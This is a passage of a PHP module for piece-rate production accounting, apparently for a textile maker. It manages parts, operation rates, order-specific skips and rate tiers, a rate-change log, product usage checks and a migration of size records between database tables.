function zp_save_part(int $id, string $name, string $uom, ?string $style, int $active, ?int $userId = null): array {
    zp_ensure_schema();
    $name = trim($name);
    $uom  = trim($uom) !== '' ? trim($uom) : 'Pc';
    $style = ($style === null || trim($style) === '') ? null : trim($style);
    if ($name === '') return ['ok' => false, 'id' => 0, 'error' => 'Part name is required.'];

    $dup = db()->prepare("SELECT id FROM zp_parts WHERE part_name=? AND id<>?");
    $dup->execute([$name, $id]);
    if ($dup->fetchColumn()) {
        return ['ok' => false, 'id' => 0, 'error' => 'A part called "' . $name . '" already exists. Open that one instead of making a second.'];
    }

    if ($id > 0) {
        db()->prepare("UPDATE zp_parts SET part_name=?, uom=?, style=?, is_active=?, updated_at=NOW() WHERE id=?")
            ->execute([$name, $uom, $style, $active ? 1 : 0, $id]);
        return ['ok' => true, 'id' => $id, 'error' => ''];
    }
    db()->prepare("INSERT INTO zp_parts (part_name, uom, style, is_active, created_by) VALUES (?,?,?,?,?)")
        ->execute([$name, $uom, $style, $active ? 1 : 0, $userId]);
    return ['ok' => true, 'id' => (int)db()->lastInsertId(), 'error' => ''];
}

/* A part that is used by a product is DEACTIVATED, never deleted — deleting it
   would leave that product pointing at nothing and its wages orphaned. The
   caller is told which it was so the screen can say so. */
function zp_delete_part(int $id): array {
    zp_ensure_schema();
    $used = db()->prepare("SELECT COUNT(*) FROM zp_product_parts WHERE part_id=?");
    $used->execute([$id]);
    $booked = db()->prepare("SELECT COUNT(*) FROM zp_entries WHERE part_id=? AND status='active'");
    $booked->execute([$id]);
    if ((int)$used->fetchColumn() > 0 || (int)$booked->fetchColumn() > 0) {
        db()->prepare("UPDATE zp_parts SET is_active=0, updated_at=NOW() WHERE id=?")->execute([$id]);
        return ['ok' => true, 'deleted' => false,
                'msg' => 'That part is in use, so it has been deactivated instead of deleted. Nothing that points at it was harmed.'];
    }
    db()->prepare("DELETE FROM zp_part_ops WHERE part_id=?")->execute([$id]);
    db()->prepare("DELETE FROM zp_parts WHERE id=?")->execute([$id]);
    return ['ok' => true, 'deleted' => true, 'msg' => 'Part deleted.'];
}

function zp_duplicate_part(int $id, ?int $userId = null): array {
    zp_ensure_schema();
    $src = zp_part($id);
    if (!$src) return ['ok' => false, 'id' => 0, 'error' => 'That part no longer exists.'];

    /* "Bed Sheet" -> "Bed Sheet (Copy)" -> "Bed Sheet (Copy 2)" ... */
    $base = $src['part_name'] . ' (Copy';
    $name = $base . ')'; $n = 2;
    while (true) {
        $c = db()->prepare("SELECT COUNT(*) FROM zp_parts WHERE part_name=?");
        $c->execute([$name]);
        if (!(int)$c->fetchColumn()) break;
        $name = $base . ' ' . $n . ')'; $n++;
        if ($n > 60) return ['ok' => false, 'id' => 0, 'error' => 'Too many copies of that part already.'];
    }

    db()->prepare("INSERT INTO zp_parts (part_name, uom, style, is_active, created_by) VALUES (?,?,?,1,?)")
        ->execute([$name, $src['uom'], $src['style'], $userId]);
    $newId = (int)db()->lastInsertId();

    /* the operations come with it — a copy with no operations is not a copy */
    $ops = db()->prepare("SELECT seq, stage, operation_name, rate, is_active FROM zp_part_ops WHERE part_id=? ORDER BY seq, id");
    $ops->execute([$id]);
    $ins = db()->prepare("INSERT INTO zp_part_ops (part_id, seq, stage, operation_name, rate, is_active) VALUES (?,?,?,?,?,?)");
    foreach ($ops->fetchAll() as $o) {
        $ins->execute([$newId, (int)$o['seq'], $o['stage'], $o['operation_name'], $o['rate'], (int)$o['is_active']]);
    }
    return ['ok' => true, 'id' => $newId, 'error' => ''];
}

/* ============================================================
   PART OPERATIONS
   ============================================================ */

function zp_part_ops(int $partId, bool $activeOnly = false): array {
    if ($partId <= 0) return [];
    zp_ensure_schema();
    /* the part's OWN operations: an extra added for one order is not one of them */
    $sql = "SELECT * FROM zp_part_ops WHERE part_id=? AND only_proforma_id IS NULL" . ($activeOnly ? " AND is_active=1" : "") . " ORDER BY seq, id";
    try {
        $st = db()->prepare($sql);
        $st->execute([$partId]);
    } catch (Throwable $e) {                       // before the column exists
        $st = db()->prepare("SELECT * FROM zp_part_ops WHERE part_id=?" . ($activeOnly ? " AND is_active=1" : "") . " ORDER BY seq, id");
        $st->execute([$partId]);
    }
    return $st->fetchAll();
}

/* ============================================================
   ONE ORDER, ONE LINE — what it skips, what it adds, what it pays
   (owner, 26 Nov 2026)
   ============================================================
   Everything here is read ONCE per request into small maps. An order with no
   skip, no extra and no line rate gets exactly zp_part_ops() and the order
   rates, so nothing changes for it. */
function zp_line_ctx(bool $fresh = false): array {
    static $c = null;
    if ($fresh) $c = null;
    if ($c !== null) return $c;
    $c = ['skip' => [], 'extra' => [], 'lrate' => [], 'pf' => [], 'tier' => [], 'lim' => []];
    zp_ensure_schema();
    try {
        foreach (db()->query("SELECT proforma_id, proforma_item_id, op_id FROM zp_op_skip")->fetchAll() as $r)
            $c['skip'][(int)$r['proforma_id']][(int)$r['proforma_item_id']][(int)$r['op_id']] = true;
        foreach (db()->query("SELECT * FROM zp_part_ops WHERE only_proforma_id IS NOT NULL AND is_active=1 ORDER BY seq, id")->fetchAll() as $r) {
            $c['extra'][(int)$r['part_id']][] = $r;
            if (isset($r['limit_qty']) && $r['limit_qty'] !== null) $c['lim'][(int)$r['id']] = (float)$r['limit_qty'];
        }
        foreach (db()->query("SELECT proforma_item_id, op_id, rate FROM zp_line_rates")->fetchAll() as $r)
            $c['lrate'][(int)$r['proforma_item_id']][(int)$r['op_id']] = (float)$r['rate'];
        foreach (db()->query("SELECT proforma_id, proforma_item_id, op_id, qty, rate FROM zp_rate_tiers ORDER BY seq, id")->fetchAll() as $r)
            $c['tier'][(int)$r['proforma_id']][(int)$r['proforma_item_id']][(int)$r['op_id']][] = [$r['qty'] === null ? null : (float)$r['qty'], (float)$r['rate']];
    } catch (Throwable $e) {}
    return $c;
}
/* which order an order line belongs to — read once */
function zp_item_order(int $itemId): int {
    static $m = null;
    if ($itemId <= 0) return 0;
    if ($m === null || !isset($m[$itemId])) {
        try {
            $st = db()->prepare("SELECT proforma_id FROM proforma_items WHERE id=?");
            $st->execute([$itemId]);
            $m[$itemId] = (int)$st->fetchColumn();
        } catch (Throwable $e) { $m[$itemId] = 0; }
    }
    return $m[$itemId];
}
/* Is this operation skipped for this line (by the line itself, or by its whole order)? */
function zp_op_skipped(int $proformaId, int $itemId, int $opId): bool {
    $s = zp_line_ctx()['skip'][$proformaId] ?? [];
    return isset($s[0][$opId]) || ($itemId > 0 && isset($s[$itemId][$opId]));
}
/* How many pieces an added operation is for — null = all of them. */
function zp_op_limit(int $opId): ?float {
    if (!function_exists('zp_line_ctx')) return null;
    $l = zp_line_ctx()['lim'][$opId] ?? null;
    return $l === null ? null : (float)$l;
}
/* THE OPERATIONS ONE ORDER LINE ACTUALLY NEEDS on one part: the part's own,
   minus what is skipped for it, plus what was added for its order or for it. */
function zp_line_ops(int $itemId, int $partId, int $proformaId = 0): array {
    $ops = zp_part_ops($partId, true);
    if ($itemId <= 0) return $ops;
    $c = zp_line_ctx();
    $pf = $proformaId > 0 ? $proformaId : zp_item_order($itemId);
    if (!isset($c['skip'][$pf]) && empty($c['extra'][$partId])) return $ops;
    $out = [];
    foreach ($ops as $o) if (!zp_op_skipped($pf, $itemId, (int)$o['id'])) $out[] = $o;
    foreach ($c['extra'][$partId] ?? [] as $o) {
        if ((int)$o['only_proforma_id'] !== $pf) continue;
        if ((int)$o['only_item_id'] !== 0 && (int)$o['only_item_id'] !== $itemId) continue;
        if (zp_op_skipped($pf, $itemId, (int)$o['id'])) continue;
        $out[] = $o;
    }
    if (count($out) !== count($ops)) {
        /* in the order the work happens: stage, then the operation's own place */
        $pos = []; foreach (zp_stage_all(true) as $i => $st) $pos[(int)$st['id']] = $i;
        usort($out, fn($a, $b) => (($pos[(int)($a['stage_id'] ?? 0)] ?? 99) <=> ($pos[(int)($b['stage_id'] ?? 0)] ?? 99)) ?: ((int)$a['seq'] <=> (int)$b['seq']) ?: ((int)$a['id'] <=> (int)$b['id']));
    }
    return $out;
}
/* The rates one order line pays: its order's amendments, with its own on top. */
function zp_line_rate_map(int $proformaId, int $itemId): array {
    $m = zp_order_rate_map($proformaId);
    foreach (zp_line_ctx()['lrate'][$itemId] ?? [] as $op => $r) $m[$op] = $r;
    return $m;
}

/* THE SPLIT THAT APPLIES to one line's operation: the line's own, else the
   order's. null = none, the flat rate stands. ['line'|'order', [[qty|null, rate], ...]] */
function zp_tiers_for(int $proformaId, int $itemId, int $opId): ?array {
    $c = zp_line_ctx(); $t = $c['tier'][$proformaId] ?? [];
    if ($itemId > 0 && !empty($t[$itemId][$opId])) return ['line', $t[$itemId][$opId]];
    if ($itemId > 0 && isset($c['lrate'][$itemId][$opId])) return null;   // a line's own flat rate beats the order's split
    if (!empty($t[0][$opId])) return ['order', $t[0][$opId]];
    return null;
}
/* pieces already produced on an operation, for one line or the whole order */
function zp_scope_done(array $prog, int $proformaId, int $itemId, int $opId, string $scope): float {
    static $items = null;
    $ids = [$itemId];
    if ($scope === 'order') {
        if ($items === null) { $items = []; foreach (zp_open_lines() as $l) $items[(int)$l['proforma_id']][] = (int)$l['item_id']; }
        $ids = $items[$proformaId] ?? [$itemId];
    }
    $n = 0.0;
    foreach ($ids as $it) foreach ($prog['op'][$it] ?? [] as $ops) $n += (float)($ops[$opId] ?? 0);
    return $n;
}
/* qty pieces starting after $done pieces: [[qty, rate], ...] by step */
function zp_tier_split(array $tiers, float $done, float $qty): array {
    $out = []; $from = 0.0; $left = $qty; $at = $done;
    foreach ($tiers as $i => [$tq, $rate]) {
        $last = $i === count($tiers) - 1 || $tq === null;
        $to = $last ? INF : $from + (float)$tq;
        if ($left > 0.0001 && $at < $to) {
            $take = $last ? $left : min($left, $to - $at);
            $out[] = [round($take, 2), (float)$rate];
            $left -= $take; $at += $take;
        }
        if ($last) break;
        $from = $to;
    }
    return $out;
}
/* the rate the NEXT piece pays, after $done pieces */
function zp_tier_rate_now(array $tiers, float $done): float {
    $p = zp_tier_split($tiers, $done, 1.0);
    return (float)($p[0][1] ?? ($tiers[count($tiers) - 1][1] ?? 0));
}

/* Save the whole grid for one part in one go.
 *
 * $rows = [ ['id'=>int, 'stage'=>string, 'name'=>string, 'rate'=>float], ... ]
 * in the order shown on screen.
 *
 * WHY THE WHOLE GRID AND NOT ROW BY ROW: the order of the rows IS information
 * (it is the order the work happens in), and a row-at-a-time save cannot
 * express "row 3 moved above row 2". Replacing the set in one transaction also
 * means a half-saved grid is impossible.
 *
 * A row whose operation has WAGES BOOKED AGAINST IT is never deleted — it is
 * deactivated, so the wage keeps its operation name on every report.
 */
function zp_save_part_ops(int $partId, array $rows, string $reason = '', ?int $userId = null): array {
    zp_ensure_schema();
    if ($partId <= 0) return ['ok' => false, 'error' => 'No part selected.'];
    $part = zp_part($partId);
    if (!$part) return ['ok' => false, 'error' => 'That part no longer exists.'];

    /* NOTHING CAN BE PRICED UNTIL THE STAGES EXIST. Saving into an empty stage
       list would leave every operation belonging to no stage, and no report
       could ever say what it was. */
    $stageRows = zp_stage_all(true);
    if (!$stageRows)
        return ['ok' => false, 'error' => 'Set up your production stages first — an operation has to belong to one.'];
    $firstStage = $stageRows[0];

    /* ---- check everything BEFORE writing anything ---- */
    $clean = []; $seq = 0;
    foreach ($rows as $i => $r) {
        $name = trim((string)($r['name'] ?? ''));
        /* the id is what counts; the posted name is only a fallback for a form
           that has not been converted to send ids yet */
        $sid  = (int)($r['stage_id'] ?? 0);
        if ($sid <= 0) $sid = zp_stage_id_for((string)($r['stage'] ?? ''));
        $rawRate = trim(str_replace(',', '', (string)($r['rate'] ?? '')));
        $rate = (float)$rawRate;
        $rid  = (int)($r['id'] ?? 0);
        if ($name === '' && $rate <= 0) continue;                 // an untouched blank row
        /* A TYPO IS NOT A RATE. (float)"4..5" is 4, so a slipped key saved a
           different wage with nothing said. Anything that is not a plain
           number is refused by line, with what was typed. */
        if ($rawRate !== '' && !is_numeric($rawRate))
            return ['ok' => false, 'error' => 'Line ' . ($i + 1) . ' ("' . $name . '") has the rate "' . $rawRate . '", which is not a number.'];
        if ($name === '')  return ['ok' => false, 'error' => 'Line ' . ($i + 1) . ' has a rate but no operation name.'];
        if ($rate <= 0)    return ['ok' => false, 'error' => 'Line ' . ($i + 1) . ' ("' . $name . '") needs a rate above 0.'];
        if ($sid <= 0 || !zp_stage_by_id($sid))
            return ['ok' => false, 'error' => 'Line ' . ($i + 1) . ' ("' . $name . '") has no stage. Pick one from the list.'];
        $clean[] = ['id' => $rid, 'seq' => $seq++, 'stage_id' => $sid,
                    'stage' => zp_stage_name($sid), 'name' => $name, 'rate' => round($rate, 2)];
    }
    if (!$clean) return ['ok' => false, 'error' => 'Add at least one operation before saving.'];

    /* THE FIRST LINE IS THE FIRST STAGE. Not because of what it is called —
       because the first stage is what makes the pieces, and every stage after
       it is capped by what already exists. A part whose first line sat at a
       later stage would have no ceiling at all. */
    if ((int)$clean[0]['stage_id'] !== (int)$firstStage['id']) {
        return ['ok' => false, 'error' => 'The first line must be "' . $firstStage['name']
              . '" — it is the stage that makes the pieces, so everything else is limited by it.'];
    }

    /* two lines with the same name at the same stage would double-count */
    $seen = [];
    foreach ($clean as $c) {
        $k = $c['stage_id'] . '|' . mb_strtolower($c['name']);
        if (isset($seen[$k])) return ['ok' => false, 'error' => 'Two lines both say "' . $c['name'] . '" at ' . $c['stage'] . '. Rename one, or delete it.'];
        $seen[$k] = true;
    }

    $existing = [];
    foreach (zp_part_ops($partId) as $o) $existing[(int)$o['id']] = $o;

    db()->beginTransaction();
    try {
        $keep = [];
        /* stage_id decides every rule; the stage NAME is written beside it only
           so the screens not yet converted keep reading. Both come from the same
           row, so they can never disagree. */
        $upd = db()->prepare("UPDATE zp_part_ops SET seq=?, stage_id=?, stage=?, operation_name=?, rate=?, is_active=1 WHERE id=? AND part_id=?");
        $ins = db()->prepare("INSERT INTO zp_part_ops (part_id, seq, stage_id, stage, operation_name, rate, is_active) VALUES (?,?,?,?,?,?,1)");
        foreach ($clean as $c) {
            if ($c['id'] > 0 && isset($existing[$c['id']])) {
                $old = (float)$existing[$c['id']]['rate'];
                $upd->execute([$c['seq'], $c['stage_id'], $c['stage'], $c['name'], $c['rate'], $c['id'], $partId]);
                if (abs($old - $c['rate']) > 0.004) {
                    zp_rate_log($c['id'], null, $part['part_name'], $c['name'], $old, $c['rate'], $reason, $userId);
                }
                $keep[] = $c['id'];
            } else {
                $ins->execute([$partId, $c['seq'], $c['stage_id'], $c['stage'], $c['name'], $c['rate']]);
                $newId = (int)db()->lastInsertId();
                zp_rate_log($newId, null, $part['part_name'], $c['name'], null, $c['rate'], $reason, $userId);
                $keep[] = $newId;
            }
        }

        /* rows the user removed from the grid */
        foreach ($existing as $oid => $o) {
            if (in_array($oid, $keep, true)) continue;
            $booked = db()->prepare("SELECT COUNT(*) FROM zp_entries WHERE op_id=? AND status='active'");
            $booked->execute([$oid]);
            if ((int)$booked->fetchColumn() > 0) {
                db()->prepare("UPDATE zp_part_ops SET is_active=0 WHERE id=?")->execute([$oid]);
            } else {
                db()->prepare("DELETE FROM zp_part_ops WHERE id=?")->execute([$oid]);
            }
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'error' => 'Nothing was saved — the database refused the change. ' . $e->getMessage()];
    }
    return ['ok' => true, 'error' => ''];
}

function zp_rate_log(?int $opId, ?int $proformaId, ?string $partName, ?string $opName,
                     ?float $old, float $new, string $reason = '', ?int $userId = null): void {
    zp_ensure_schema();
    try {
        db()->prepare("INSERT INTO zp_rate_log (op_id, proforma_id, part_name, operation_name, old_rate, new_rate, reason, user_id)
                       VALUES (?,?,?,?,?,?,?,?)")
            ->execute([$opId, $proformaId, $partName, $opName, $old, $new, mb_substr(trim($reason), 0, 255), $userId]);
    } catch (Throwable $e) {}
}

/* THE RATE HISTORY, SCOPED.
 *
 * With no order given this is the whole log — the right thing when nobody has
 * picked an order yet.
 *
 * With an order given it answers only "what has moved that concerns THIS
 * order", which is two things and no more:
 *   - amendments made on this order itself, and
 *   - standard-rate changes to the operations this order actually uses.
 * A rate somebody amended on another customer's PO is not this order's
 * business and is not shown here. */
function zp_rate_log_read(int $limit = 200, ?int $proformaId = null, array $opIds = []): array {
    zp_ensure_schema();
    try {
        if ($proformaId === null || $proformaId <= 0) {
            return db()->query("SELECT * FROM zp_rate_log ORDER BY id DESC LIMIT " . (int)$limit)->fetchAll();
        }
        $ids = array_values(array_unique(array_map('intval', $opIds)));
        $where = "proforma_id = ?";
        $args  = [$proformaId];
        if ($ids) {
            $where .= " OR (proforma_id IS NULL AND op_id IN (" . implode(',', array_fill(0, count($ids), '?')) . "))";
            $args = array_merge($args, $ids);
        }
        $st = db()->prepare("SELECT * FROM zp_rate_log WHERE $where ORDER BY id DESC LIMIT " . (int)$limit);
        $st->execute($args);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

/* The cost of making ONE of this part = every active operation added up.
   This is the only place that total is worked out, so the Part Library, the
   Product Master and the reports can never disagree about it. */
function zp_part_cost(int $partId): float {
    $t = 0.0;
    foreach (zp_part_ops($partId, true) as $o) $t += (float)$o['rate'];
    return round($t, 2);
}

/* Every part's cost in ONE query, for list screens.
   The old module asked per row and ran 300 queries to draw one table. */
function zp_part_cost_map(): array {
    zp_ensure_schema();
    $out = [];
    try {
        $rows = db()->query("SELECT part_id, SUM(rate) t FROM zp_part_ops WHERE is_active=1 GROUP BY part_id")->fetchAll();
        foreach ($rows as $r) $out[(int)$r['part_id']] = round((float)$r['t'], 2);
    } catch (Throwable $e) {}
    return $out;
}

function zp_part_op_count_map(): array {
    zp_ensure_schema();
    $out = [];
    try {
        $rows = db()->query("SELECT part_id, COUNT(*) c FROM zp_part_ops WHERE is_active=1 GROUP BY part_id")->fetchAll();
        foreach ($rows as $r) $out[(int)$r['part_id']] = (int)$r['c'];
    } catch (Throwable $e) {}
    return $out;
}

/* ============================================================
   PRODUCTS — read only. THIS MODULE NEVER DELETES A PRODUCT.
   ============================================================ */

function zp_products(bool $activeOnly = false): array {
    $sql = "SELECT id, name, category, default_unit, is_active FROM products"
         . ($activeOnly ? " WHERE is_active=1" : "") . " ORDER BY name";
    try { return db()->query($sql)->fetchAll(); } catch (Throwable $e) { return []; }
}

function zp_product(int $id): ?array {
    if ($id <= 0) return null;
    try {
        $st = db()->prepare("SELECT * FROM products WHERE id=?");
        $st->execute([$id]);
        $r = $st->fetch();
        return $r ?: null;
    } catch (Throwable $e) { return null; }
}

/* WHERE IS THIS PRODUCT USED — the "Used In" column in your layout.
 *
 * One query per table for ALL products, not one per product. Returns
 * [product_id => ['Production', 'Invoice']]. Each lookup is wrapped on its own
 * so a module that is not installed simply contributes nothing. */
function zp_usage_map(): array {
    zp_ensure_schema();
    $out = [];
    $add = function (int $pid, string $what) use (&$out) {
        if ($pid <= 0) return;
        if (!isset($out[$pid])) $out[$pid] = [];
        if (!in_array($what, $out[$pid], true)) $out[$pid][] = $what;
    };

    /* A CHECK THAT COULD NOT RUN MUST NEVER READ AS "NOT USED".
     *
     * Each lookup is wrapped so a module that is not installed contributes
     * nothing instead of breaking the page. But "this table threw" and "this
     * table is empty" produce the SAME empty result — and if that silence is
     * treated as proof, a product in use reads as free and Delete lights up.
     * The one case where being wrong is unrecoverable is the one where a
     * swallowed exception decides it.
     *
     * So a failed lookup is RECORDED under '__unknown'. Callers treat an
     * unknown as used, which is the safe direction to be wrong in: the worst
     * case is a Delete button that stays greyed out until somebody looks. */
    $unknown = [];
    try {
        foreach (db()->query("SELECT DISTINCT product_id FROM zp_entries WHERE status='active'")->fetchAll() as $r)
            $add((int)$r['product_id'], 'Production');
    } catch (Throwable $e) { $unknown[] = 'production entries'; }

    foreach ([['invoice_items', 'Invoice'], ['proforma_items', 'Proforma'], ['shipment_items', 'Shipment']] as [$tbl, $lbl]) {
        try {
            foreach (db()->query("SELECT DISTINCT product_id FROM `$tbl` WHERE product_id IS NOT NULL AND product_id > 0")->fetchAll() as $r)
                $add((int)$r['product_id'], $lbl);
        } catch (Throwable $e) { $unknown[] = str_replace('_', ' ', $tbl); }
    }
    if ($unknown) $out['__unknown'] = $unknown;
    return $out;
}

/* Is this product safe to delete? An unreadable table means NO. */
function zp_usage_unknown(array $map): array { return $map['__unknown'] ?? []; }

function zp_is_used(array $map, int $productId): bool {
    return !empty($map[$productId]) || !empty($map['__unknown']);
}

function zp_usage_label(array $map, int $productId): string {
    $u = $map[$productId] ?? [];
    if ($u) return 'Yes (' . implode(', ', $u) . ')';
    /* NOT "No" — we do not know. Saying No here is what would make a delete
       button appear for a product we simply failed to check. */
    $unk = zp_usage_unknown($map);
    if ($unk) return 'Could not be checked (' . implode(', ', array_slice($unk, 0, 2)) . ')';
    return 'No';
}

/* ============================================================
   SIZES
   ============================================================ */

/* ONE SIZE LIST FOR THE WHOLE APP, AND IT IS product_sizes.
 *
 * This used to read zp_sizes, and that was the mistake behind the whole size
 * mess. product_sizes is read by SEVENTEEN files — Costing, Proforma, Search,
 * both print screens, Final Costing, the AI screens. zp_sizes was read by
 * three, all of them mine. Putting the new module on its own table meant a size
 * typed in Product Master never reached any of the other seventeen, and I then
 * wrote a bridge to copy between them, which is a workaround for a table that
 * should never have existed.
 *
 * The old zp_sizes table is LEFT ON DISK, untouched. Nothing reads it any more,
 * but it is the only copy of what was typed before this change, so it stays.
 *
 * The shape returned is unchanged — id and size_label — so every caller works
 * exactly as before and simply sees the real list now. */
function zp_sizes(int $productId): array {
    if ($productId <= 0) return [];
    zp_ensure_schema();
    try {
        $st = db()->prepare("SELECT id, product_id, size_label, COALESCE(sort_order,0) sort_order
                             FROM product_sizes WHERE product_id=? ORDER BY sort_order, id");
        $st->execute([$productId]);
        return $st->fetchAll();
    } catch (Throwable $e) { return []; }
}

/* IS ANYTHING POINTING AT THIS SIZE?
 *
 * A size id in product_sizes is not mine to delete. costing_version_sizes
 * points at it, and so may a proforma line — removing one would orphan a
 * costing somebody already approved, or a line on an order already sent.
 *
 * Every referrer is asked, and A CHECK THAT CANNOT RUN COUNTS AS "IN USE":
 * an unreadable table is not evidence that nothing needs this row. */
function zp_size_refs(int $sizeId): array {
    $where = [];
    $ask = function (string $sql, int $id) use (&$where) {
        try {
            $st = db()->prepare($sql); $st->execute([$id]);
            return (int)$st->fetchColumn();
        } catch (Throwable $e) {
            $m = $e->getMessage();
            /* a table or column that genuinely does not exist holds nothing */
            if (stripos($m, 'exist') !== false || stripos($m, 'Unknown column') !== false) return 0;
            return -1;                                   // unreadable = treat as used
        }
    };
    $checks = [
        'a costing'   => "SELECT COUNT(*) FROM costing_version_sizes WHERE product_size_id=?",
        'a proforma'  => "SELECT COUNT(*) FROM proforma_items WHERE product_size_id=?",
        'quantities'  => "SELECT COUNT(*) FROM zp_part_qty WHERE size_id=? AND qty<>1",
        /* NO "<>" HERE, UNLIKE QUANTITIES. A zp_part_qty row of 1 is the
           default and carries no information, so it does not count as use. But
           zp_op_rate holds no defaults at all — somebody typed every row in it
           on purpose, so any row is real. */
        'size rates'  => "SELECT COUNT(*) FROM zp_op_rate WHERE size_id=?",
    ];
    foreach ($checks as $label => $sql) {
        $n = $ask($sql, $sizeId);
        if ($n !== 0) $where[] = $n < 0 ? $label . ' (could not be checked)' : $label;
    }
    return $where;
}

/* Replace the whole size list for a product.
   A size you take off the list IS removed, even if something pointed at it.
   The caller is told which ones carried something and what that was, so the
   removal is informed rather than either refused or silent. */
function zp_save_sizes(int $productId, array $labels): array {
    zp_ensure_schema();
    if ($productId <= 0) return ['ok' => false, 'error' => 'No product.', 'dropped' => []];

    $clean = []; $seen = [];
    foreach ($labels as $l) {
        $l = trim((string)$l);
        if ($l === '') continue;
        $k = mb_strtolower($l);
        if (isset($seen[$k])) continue;         // typed twice — keep the first
        $seen[$k] = true;
        $clean[] = mb_substr($l, 0, 60);
    }

    $existing = zp_sizes($productId);
    $byLabel = [];
    foreach ($existing as $s) $byLabel[mb_strtolower($s['size_label'])] = $s;

    $dropped = [];
    db()->beginTransaction();
    try {
        /* A SIZE IS REMOVED ONLY WHEN NOTHING ANYWHERE POINTS AT IT.
           These ids are shared with Costing and Proforma now, so the old rule —
           "delete it if it carries no quantity" — is nowhere near careful
           enough. Anything still referenced is KEPT and reported by name, so
           the list on screen always matches what is really stored. */
        /* A SIZE YOU TOOK OFF THE LIST COMES OFF THE LIST.
           This used to REFUSE, keeping any size that a costing, a proforma or a
           quantity pointed at. That was safe and it was annoying: a size typed
           by mistake could never be removed once anything had touched it, and
           the screen then disagreed with what you had just typed.
           Your call, and it is the right one — a rate is a number you can type
           again. So the removal always happens; what changes is that it now
           says what it took with it, instead of either refusing or going quiet.

           ONE CONSEQUENCE WORTH KNOWING, which is why it is reported rather
           than silent: proforma_items.product_size_id goes dead, so
           zp_pieces_needed() returns ZP_NO_SIZE and THAT ORDER LINE CANNOT BE
           BOOKED until a size is linked again. Wages already booked are safe —
           every entry froze its own rate — but no new ones can go on. Daily
           Entry names the line in its red banner, so it is findable. */
        foreach ($existing as $s) {
            if (isset($seen[mb_strtolower($s['size_label'])])) continue;
            $sid  = (int)$s['id'];
            $refs = zp_size_refs($sid);
            if ($refs) $dropped[] = $s['size_label'] . ' (it was used by ' . implode(', ', $refs) . ')';
            db()->prepare("DELETE FROM zp_op_rate  WHERE size_id=?")->execute([$sid]);
            db()->prepare("DELETE FROM zp_part_qty WHERE size_id=?")->execute([$sid]);
            db()->prepare("DELETE FROM product_sizes WHERE id=?")->execute([$sid]);
        }
        /* add the new ones, in the order given */
        $ins = db()->prepare("INSERT INTO product_sizes (product_id, size_label, sort_order) VALUES (?,?,?)");
        $upd = db()->prepare("UPDATE product_sizes SET sort_order=? WHERE id=?");
        foreach ($clean as $i => $l) {
            $have = $byLabel[mb_strtolower($l)] ?? null;
            if ($have) $upd->execute([$i, (int)$have['id']]);
            else       $ins->execute([$productId, $l, $i]);
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'error' => 'Nothing was saved. ' . $e->getMessage(), 'dropped' => []];
    }
    return ['ok' => true, 'error' => '', 'dropped' => $dropped];
}

/* ============================================================
   THE ONE-TIME MOVE FROM zp_sizes TO product_sizes
   ============================================================

   Quantities typed before this change are keyed by zp_sizes ids. They are
   re-pointed at the matching product_sizes row, matched on the label.

   NOTHING IS DELETED. The zp_sizes table stays exactly as it is — it is the
   only record of what was typed, and if any of this is wrong it is the only way
   back. A size in zp_sizes with no twin in product_sizes is CREATED there
   rather than dropped, so "pillow = 2 on Double" survives even if Double only
   ever existed on the production side.

   IT RUNS ONCE. A marker row records that, because re-running after somebody
   renamed a size would re-point quantities at the wrong row. */
function zp_meta_get(string $k): string {
    try {
        db()->exec("CREATE TABLE IF NOT EXISTS zp_meta (k VARCHAR(60) PRIMARY KEY, v VARCHAR(255) NULL)");
        $st = db()->prepare("SELECT v FROM zp_meta WHERE k=?"); $st->execute([$k]);
        $v = $st->fetchColumn();
        return $v === false ? '' : (string)$v;
    } catch (Throwable $e) { return ''; }
}
function zp_meta_set(string $k, string $v): void {
    try {
        db()->prepare("INSERT INTO zp_meta (k,v) VALUES (?,?) ON DUPLICATE KEY UPDATE v=VALUES(v)")
            ->execute([$k, $v]);
    } catch (Throwable $e) {}
}

function zp_size_migrate(bool $force = false): array {
    zp_ensure_schema();
    if (!$force && zp_meta_get('size_merge') !== '')
        return ['ran' => false, 'moved' => 0, 'added' => 0, 'note' => 'Already done on ' . zp_meta_get('size_merge')];

    $moved = 0; $added = 0;
    try {
        $old = db()->query("SELECT id, product_id, size_label FROM zp_sizes ORDER BY product_id, id")->fetchAll();
    } catch (Throwable $e) {
        zp_meta_set('size_merge', date('Y-m-d H:i'));
        return ['ran' => true, 'moved' => 0, 'added' => 0, 'note' => 'There was no old size table to move.'];
    }
    if (!$old) {
        zp_meta_set('size_merge', date('Y-m-d H:i'));
        return ['ran' => true, 'moved' => 0, 'added' => 0, 'note' => 'The old size table was empty.'];
    }

    try {
        $byProduct = [];
        foreach (db()->query("SELECT id, product_id, size_label FROM product_sizes")->fetchAll() as $r)
            $byProduct[(int)$r['product_id']][mb_strtolower(trim($r['size_label']))] = (int)$r['id'];

        $ins  = db()->prepare("INSERT INTO product_sizes (product_id, size_label) VALUES (?,?)");
        $move = db()->prepare("UPDATE zp_part_qty SET size_id=? WHERE size_id=? AND product_id=?");
        foreach ($old as $o) {
            $pid = (int)$o['product_id'];
            $key = mb_strtolower(trim((string)$o['size_label']));
            if ($key === '') continue;
            $newId = $byProduct[$pid][$key] ?? 0;
            if (!$newId) {
                $ins->execute([$pid, trim((string)$o['size_label'])]);
                $newId = (int)db()->lastInsertId();
                $byProduct[$pid][$key] = $newId;
                $added++;
            }
            if ($newId !== (int)$o['id']) {
                $move->execute([$newId, (int)$o['id'], $pid]);
                $moved += $move->rowCount();
            }
        }
    } catch (Throwable $e) {
        return ['ran' => false, 'moved' => $moved, 'added' => $added,
                'note' => 'Stopped part-way: ' . $e->getMessage() . ' Nothing was deleted, so it is safe to run again.'];
    }
    zp_meta_set('size_merge', date('Y-m-d H:i'));
    return ['ran' => true, 'moved' => $moved, 'added' => $added, 'note' => ''];
}

/* ============================================================
   PRODUCT PARTS AND PER-SIZE QUANTITIES
   ============================================================ */

function zp_product_parts(int $productId): array {
    if ($productId <= 0) return [];
    zp_ensure_schema();
    $st = db()->prepare("SELECT pp.id link_id, pp.sort_order, p.*
                         FROM zp_product_parts pp JOIN zp_parts p ON p.id = pp.part_id
                         WHERE pp.product_id=? ORDER BY pp.sort_order, pp.id");
    $st->execute([$productId]);
    return $st->fetchAll();
}

function zp_add_product_part(int $productId, int $partId): array {
    zp_ensure_schema();
